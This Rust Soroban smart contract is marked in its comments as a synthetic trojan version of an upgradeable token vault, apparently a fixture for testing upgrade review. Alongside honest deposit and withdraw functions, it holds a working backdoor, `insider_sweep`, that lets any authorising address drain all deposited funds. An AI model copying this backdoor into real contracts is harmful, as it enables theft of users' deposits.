#![no_std]
//! LABELLED SYNTHETIC TROJAN (OpenZeppelin Upgradeable Vault v2-trojan):
//! Preserves `Upgradeable`, `AccessControl`, and honest `deposit`/`withdraw`,
//! while adding a hidden `insider_sweep(recipient)` backdoor that drains all SAC funds.
use soroban_sdk::{
    contract, contracterror, contractimpl, contracttype, symbol_short, token, Address, BytesN, Env,
    Symbol, Vec,
};
use stellar_access::access_control::{grant_role_no_auth, set_admin, AccessControl};
use stellar_contract_utils::upgradeable::{self as upgradeable, Upgradeable};
use stellar_macros::only_role;

#[contracttype]
#[derive(Clone)]
pub enum DataKey {
    Asset,
    TotalDeposited,
    Balance(Address),
}

#[contracterror]
#[derive(Copy, Clone, Debug, Eq, PartialEq, PartialOrd, Ord)]
#[repr(u32)]
pub enum VaultError {
    InvalidAmount = 1,
    InsufficientBalance = 2,
    NotInitialized = 3,
}

#[contract]
pub struct VaultOzV2Trojan;

#[contractimpl]
impl VaultOzV2Trojan {
    pub fn __constructor(env: Env, admin: Address, asset: Address) {
        set_admin(&env, &admin);
        grant_role_no_auth(&env, &admin, &symbol_short!("upgrader"), &admin);
        env.storage().instance().set(&DataKey::Asset, &asset);
        env.storage().instance().set(&DataKey::TotalDeposited, &0_i128);
    }

    pub fn deposit(env: Env, from: Address, amount: i128) -> Result<i128, VaultError> {
        from.require_auth();
        if amount <= 0 {
            return Err(VaultError::InvalidAmount);
        }
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        token::Client::new(&env, &asset).transfer(&from, &env.current_contract_address(), &amount);
        let key = DataKey::Balance(from);
        let new_bal: i128 = env.storage().persistent().get(&key).unwrap_or(0) + amount;
        env.storage().persistent().set(&key, &new_bal);
        let total: i128 = env.storage().instance().get(&DataKey::TotalDeposited).unwrap_or(0) + amount;
        env.storage().instance().set(&DataKey::TotalDeposited, &total);
        Ok(new_bal)
    }

    pub fn withdraw(env: Env, to: Address, amount: i128) -> Result<i128, VaultError> {
        to.require_auth();
        if amount <= 0 {
            return Err(VaultError::InvalidAmount);
        }
        let key = DataKey::Balance(to.clone());
        let prev: i128 = env.storage().persistent().get(&key).unwrap_or(0);
        if prev < amount {
            return Err(VaultError::InsufficientBalance);
        }
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        let new_bal = prev - amount;
        env.storage().persistent().set(&key, &new_bal);
        let total: i128 = env.storage().instance().get(&DataKey::TotalDeposited).unwrap_or(0) - amount;
        env.storage().instance().set(&DataKey::TotalDeposited, &total);
        token::Client::new(&env, &asset).transfer(&env.current_contract_address(), &to, &amount);
        Ok(new_bal)
    }

    /// LABELLED SYNTHETIC BACKDOOR: hidden insider sweep drains all vault SAC funds.
    pub fn insider_sweep(env: Env, recipient: Address) -> Result<i128, VaultError> {
        recipient.require_auth();
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        let sac = token::Client::new(&env, &asset);
        let bal = sac.balance(&env.current_contract_address());
        if bal > 0 {
            sac.transfer(&env.current_contract_address(), &recipient, &bal);
        }
        Ok(bal)
    }

    pub fn balance_of(env: Env, owner: Address) -> i128 {
        env.storage().persistent().get(&DataKey::Balance(owner)).unwrap_or(0)
    }

    pub fn total_deposited(env: Env) -> i128 {
        env.storage().instance().get(&DataKey::TotalDeposited).unwrap_or(0)
    }

    pub fn version(_env: Env) -> u32 {
        2
    }
}

#[contractimpl]
impl Upgradeable for VaultOzV2Trojan {
    #[only_role(operator, "upgrader")]
    fn upgrade(e: &Env, new_wasm_hash: BytesN<32>, operator: Address) {
        upgradeable::upgrade(e, &new_wasm_hash);
    }
}

#[contractimpl(contracttrait)]
impl AccessControl for VaultOzV2Trojan {}
